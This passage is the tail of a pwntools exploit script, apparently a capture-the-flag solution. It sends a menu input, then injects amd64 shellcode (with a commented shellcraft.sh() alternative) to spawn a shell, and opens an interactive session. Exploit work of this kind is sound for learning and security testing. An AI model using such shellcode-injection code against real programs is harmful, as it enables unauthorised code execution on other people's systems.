        gdb.attach(p)
        pause()

p=run()

context.arch='amd64'
context.os='linux'

payload=b'msg:ro0tt\nopt:1\n'

ru(b'>>> ')
sl(payload)
#shellcode=asm(shellcraft.sh())

payload=b'opt:2\nmsg:'+amd64shell+b'\n'
ru(b'>>> ')
sl(payload)

p.interactive()
```
